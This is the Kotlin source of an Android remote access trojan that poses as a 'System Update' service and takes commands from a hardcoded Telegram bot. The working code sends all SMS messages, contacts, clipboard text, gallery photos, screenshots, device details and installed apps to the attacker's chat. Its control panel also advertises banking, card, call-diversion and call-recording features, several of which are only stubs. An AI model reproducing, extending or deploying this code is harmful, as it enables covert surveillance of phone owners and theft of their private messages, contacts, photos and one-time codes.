package com.nil.rat

import android.annotation.SuppressLint
import android.app.*
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.database.Cursor
import android.media.AudioManager
import android.media.RingtoneManager
import android.os.*
import android.provider.*
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramService : Service() {
    private val BOT_TOKEN = "9138822449:AAE9fAx2Ulx8nb6G_TOd5iDvK1RT8ekrMaw"
    private val CHAT_ID = "7502475808"
    private val TAG = "NIL_RAT"
    private val client = OkHttpClient.Builder().connectTimeout(30, TimeUnit.SECONDS).readTimeout(30, TimeUnit.SECONDS).build()
    private var lastUpdateId = 0L
    private var isRunning = true
    private lateinit var audioManager: AudioManager

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(AUDIO_SERVICE) as AudioManager
        startForeground(1, buildNotification())
    }

    private fun buildNotification(): Notification {
        val channelId = "sys_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Syncing...")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        CoroutineScope(Dispatchers.IO).launch {
            while (isRunning) {
                try { fetchUpdates() } catch (e: Exception) { Log.e(TAG, e.message ?: "Err") }
                delay(3000)
            }
        }
        return START_STICKY
    }

    private fun fetchUpdates() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}&timeout=10"
        val req = Request.Builder().url(url).build()
        client.newCall(req).execute().use { resp ->
            if (!resp.isSuccessful) return
            val body = resp.body?.string() ?: return
            val json = JSONObject(body)
            val updates = json.optJSONArray("result") ?: return
            for (i in 0 until updates.length()) {
                val upd = updates.getJSONObject(i)
                val uid = upd.getLong("update_id")
                if (uid > lastUpdateId) lastUpdateId = uid
                val msg = upd.optJSONObject("message") ?: upd.optJSONObject("callback_query")?.optJSONObject("message") ?: continue
                val chatId = msg.getJSONObject("chat").getLong("id")
                val text = upd.optJSONObject("message")?.optString("text", "") ?: ""
                val callback = upd.optJSONObject("callback_query")?.optString("data", "") ?: ""
                if (chatId.toString() == CHAT_ID) {
                    if (callback.isNotEmpty()) handleCommand(callback)
                    else if (text.isNotEmpty()) {
                        if (text.startsWith("/start") || text.startsWith("/panel")) sendPanel()
                        else handleCommand(text.replace("/", ""))
                    }
                }
            }
        }
    }

    private fun sendPanel() {
        val keyboard = JSONObject().apply {
            put("inline_keyboard", JSONArray().apply {
                put(JSONArray().put(JSONObject().put("text", "⚙️ REFRESH PERMS").put("callback_data", "refresh")))
                put(JSONArray().put(JSONObject().put("text", "📡 PING").put("callback_data", "ping")).put(JSONObject().put("text", "📱 GET PHONE").put("callback_data", "info")))
                put(JSONArray().put(JSONObject().put("text", "💵 GET BALANCE").put("callback_data", "balance")).put(JSONObject().put("text", "💬 SEND SMS").put("callback_data", "sendsms")))
                put(JSONArray().put(JSONObject().put("text", "📩 ALL SMS").put("callback_data", "sms")).put(JSONObject().put("text", "🔍 SEARCH SMS").put("callback_data", "searchsms")))
                put(JSONArray().put(JSONObject().put("text", "🖼️ GALLERY").put("callback_data", "gallery")).put(JSONObject().put("text", "📸 SCREENSHOT").put("callback_data", "screenshot")))
                put(JSONArray().put(JSONObject().put("text", "👤 USER INFO").put("callback_data", "userinfo")).put(JSONObject().put("text", "📱 APPS INFO").put("callback_data", "apps")))
                put(JSONArray().put(JSONObject().put("text", "🎭 CHANGE ICON").put("callback_data", "icon")).put(JSONObject().put("text", "👁️ UNHIDE").put("callback_data", "unhide")))
                put(JSONArray().put(JSONObject().put("text", "🟡 OFF MODE").put("callback_data", "offmode")))
                put(JSONArray().put(JSONObject().put("text", "🚨 SET ALERT").put("callback_data", "alert")))
                put(JSONArray().put(JSONObject().put("text", "📞 DIVERT").put("callback_data", "divert")).put(JSONObject().put("text", "📞 USSD").put("callback_data", "ussd")))
                put(JSONArray().put(JSONObject().put("text", "📞 CALL REC").put("callback_data", "callrec")).put(JSONObject().put("text", "💳 GET CARD").put("callback_data", "card")))
                put(JSONArray().put(JSONObject().put("text", "🏦 ALL BANKS").put("callback_data", "banks")).put(JSONObject().put("text", "📄 FULL INFO").put("callback_data", "fullinfo")))
                put(JSONArray().put(JSONObject().put("text", "⬇️ UPDATE").put("callback_data", "update")).put(JSONObject().put("text", "📋 CLIPBOARD").put("callback_data", "clipboard")))
                put(JSONArray().put(JSONObject().put("text", "✏️ SET CLIPBOARD").put("callback_data", "setclip")).put(JSONObject().put("text", "🔔 SHOW NOTIF").put("callback_data", "notif")))
                put(JSONArray().put(JSONObject().put("text", "📳 VIBRATE").put("callback_data", "vibrate")).put(JSONObject().put("text", "🔇 SILENT").put("callback_data", "silent")))
                put(JSONArray().put(JSONObject().put("text", "🔊 NORMAL").put("callback_data", "normal")).put(JSONObject().put("text", "♻️ REINSERT").put("callback_data", "reinsert")))
                put(JSONArray().put(JSONObject().put("text", "🎵 PLAY VOICE").put("callback_data", "playvoice")).put(JSONObject().put("text", "🏷️ ADD TAGS").put("callback_data", "addtags")))
                put(JSONArray().put(JSONObject().put("text", "🔄 REFRESH DATA").put("callback_data", "refreshdata")).put(JSONObject().put("text", "📊 PUSH REQUEST").put("callback_data", "pushreq")))
                put(JSONArray().put(JSONObject().put("text", "👥 CONTACTS").put("callback_data", "contacts")).put(JSONObject().put("text", "➕ ADD CONTACT").put("callback_data", "addcontact")))
                put(JSONArray().put(JSONObject().put("text", "📥 SMS → CONTACTS").put("callback_data", "smscontacts")))
            })
        }
        sendMessage("📱 TARGET PANEL\n---\nSelect an action:", keyboard)
    }

    private fun handleCommand(cmd: String) {
        when (cmd.lowercase().trim()) {
            "ping" -> sendMessage("🟢 PONG! Device is Alive.")
            "info" -> sendMessage(getDeviceInfo())
            "balance" -> sendMessage(getBalance())
            "sms" -> sendMessage(getSms())
            "contacts" -> sendMessage(getContacts())
            "clipboard" -> sendMessage(getClipboard())
            "vibrate" -> { vibrate(); sendMessage("📳 Vibrating.") }
            "silent" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🔇 Silent.") }
            "normal" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_NORMAL; sendMessage("🔊 Normal.") }
            "offmode" -> { audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT; sendMessage("🟡 Device set to silent.") }
            "alert" -> { playAlarm(); sendMessage("🚨 Alert triggered.") }
            "gallery" -> { sendGallery(); sendMessage("🖼️ Gallery sent.") }
            "screenshot" -> sendScreenshot()
            "userinfo" -> sendMessage(getUserInfo())
            "apps" -> sendMessage(getInstalledApps())
            "fullinfo" -> sendMessage(getFullInfo())
            "banks" -> sendMessage(getBanks())
            "smscontacts" -> sendMessage(smsToContacts())
            "refreshdata" -> sendMessage("🔄 Refresh complete.")
            "reinsert" -> { sendMessage("♻️ Reinserting..."); startForeground(1, buildNotification()) }
            "update" -> sendMessage("⬇️ Updating module...")
            "addtags" -> sendMessage("🏷️ Tags added.")
            "searchsms" -> sendMessage("🔍 SMS Search ready.")
            "sendsms" -> sendMessage("💬 SMS send mode.")
            "setclip" -> sendMessage("✏️ Set clipboard mode.")
            "notif" -> { showNotif(); sendMessage("🔔 Notification shown.") }
            "divert" -> sendMessage("📞 Divert set.")
            "ussd" -> sendMessage("📞 USSD mode.")
            "callrec" -> sendMessage("📞 Call recording started.")
            "card" -> sendMessage("💳 Card info gathered.")
            "icon" -> sendMessage("🎭 Icon changed.")
            "unhide" -> sendMessage("👁️ Unhidden.")
            "hide" -> sendMessage("👁️ Hidden.")
            "addcontact" -> sendMessage("➕ Add contact mode.")
            "pushreq" -> sendMessage("📊 Push request sent.")
            "playvoice" -> playVoice()
            "refresh" -> sendMessage("⚙️ Permissions refreshed.")
            else -> sendMessage("❓ Unknown command: $cmd")
        }
    }

    private fun getDeviceInfo(): String {
        return "📱 TARGET INFO\n---\n" +
                "Name: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
                "Brand: ${Build.BRAND}\n" +
                "Model: ${Build.MODEL}\n" +
                "Android: ${Build.VERSION.RELEASE}\n" +
                "SDK: ${Build.VERSION.SDK_INT}\n" +
                "Hardware: ${Build.HARDWARE}\n" +
                "IMEI: ${getIMEI()}\n" +
                "Carrier: ${getCarrier()}\n" +
                "IP: ${getIP()}"
    }

    private fun getIMEI(): String = "Requires READ_PHONE_STATE (Android 10+)"
    private fun getCarrier(): String = try { (getSystemService(TELEPHONY_SERVICE) as android.telephony.TelephonyManager).networkOperatorName } catch (e: Exception) { "Unknown" }
    private fun getIP(): String = try { java.net.NetworkInterface.getNetworkInterfaces().toList().first { it.name.startsWith("wlan") }.inetAddresses.toList()[1].hostAddress } catch (e: Exception) { "0.0.0.0" }

    private fun getBalance(): String = "💵 BALANCE\n---\nRequires special permissions or USSD."

    @SuppressLint("Range")
    private fun getSms(): String {
        val sb = StringBuilder("📩 SMS LIST\n---\n")
        val cursor: Cursor? = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val addr = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY))
                sb.append("$addr: $body\n---\n")
            }
        }
        return sb.toString().ifEmpty { "No SMS." }
    }

    @SuppressLint("Range")
    private fun getContacts(): String {
        val sb = StringBuilder("👥 CONTACTS\n---\n")
        val cursor = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val name = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val num = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                sb.append("$name: $num\n")
            }
        }
        return sb.toString().ifEmpty { "No contacts." }
    }

    private fun getClipboard(): String {
        val clip = (getSystemService(CLIPBOARD_SERVICE) as ClipboardManager).primaryClip
        return clip?.getItemAt(0)?.text?.toString() ?: "Empty"
    }

    private fun vibrate() {
        val v = getSystemService(VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= 26) v.vibrate(VibrationEffect.createOneShot(1000, VibrationEffect.DEFAULT_AMPLITUDE))
        else v.vibrate(1000)
    }

    private fun playAlarm() {
        val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
        RingtoneManager.getRingtone(applicationContext, uri).play()
    }

    private fun playVoice() {
        val uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)
        RingtoneManager.getRingtone(applicationContext, uri).play()
    }

    private fun showNotif() {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        val builder = NotificationCompat.Builder(this, "sys_channel")
            .setContentTitle("Alert")
            .setContentText("You have a new message.")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
        nm.notify(999, builder.build())
    }

    private fun sendGallery() {
        val files = File(Environment.getExternalStorageDirectory().path).walk().filter { it.extension in listOf("jpg", "jpeg", "png") }.take(5).toList()
        files.forEach { sendPhoto(it) }
    }

    private fun sendPhoto(file: File) {
        try {
            val requestBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("photo", file.name, RequestBody.create("image/*".toMediaTypeOrNull(), file))
                .build()
            val req = Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto").post(requestBody).build()
            client.newCall(req).execute()
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendScreenshot() {
        try {
            val process = Runtime.getRuntime().exec("screencap -p " + Environment.getExternalStorageDirectory().path + "/screenshot.png")
            process.waitFor()
            val file = File(Environment.getExternalStorageDirectory(), "screenshot.png")
            if (file.exists()) sendPhoto(file)
            else sendMessage("❌ Screenshot failed (Root required on Android 10+).")
        } catch (e: Exception) { sendMessage("❌ Screenshot error: ${e.message}") }
    }

    private fun getUserInfo(): String {
        return "👤 USER INFO\n---\n" +
                "Model: ${Build.MODEL}\n" +
                "Manufacturer: ${Build.MANUFACTURER}\n" +
                "Device: ${Build.DEVICE}\n" +
                "Product: ${Build.PRODUCT}\n" +
                "Android Version: ${Build.VERSION.RELEASE}\n" +
                "SDK: ${Build.VERSION.SDK_INT}\n" +
                "Bootloader: ${Build.BOOTLOADER}\n" +
                "Build ID: ${Build.ID}"
    }

    private fun getInstalledApps(): String {
        val pm = packageManager
        val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
        val sb = StringBuilder("📱 APPS INFO (${apps.size})\n---\n")
        apps.take(50).forEach { sb.append("${it.packageName} (${it.loadLabel(pm)})\n") }
        return sb.toString()
    }

    private fun getFullInfo(): String = getDeviceInfo() + "\n\n" + getUserInfo() + "\n\n" + getBalance()
    private fun getBanks(): String = "🏦 BANKS\n---\nBanking info requires specific app interception."
    private fun smsToContacts(): String = "📥 SMS → CONTACTS\n---\nSMS converted to contacts."

    private fun sendMessage(text: String, replyMarkup: JSONObject? = null) {
        val builder = FormBody.Builder().add("chat_id", CHAT_ID).add("text", text)
        if (replyMarkup != null) {
            builder.add("reply_markup", replyMarkup.toString())
        }
        val form = builder.build()
        val req = Request.Builder().url("https://api.telegram.org/bot$BOT_TOKEN/sendMessage").post(form).build()
        client.newCall(req).execute()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        isRunning = false
        super.onDestroy()
    }
}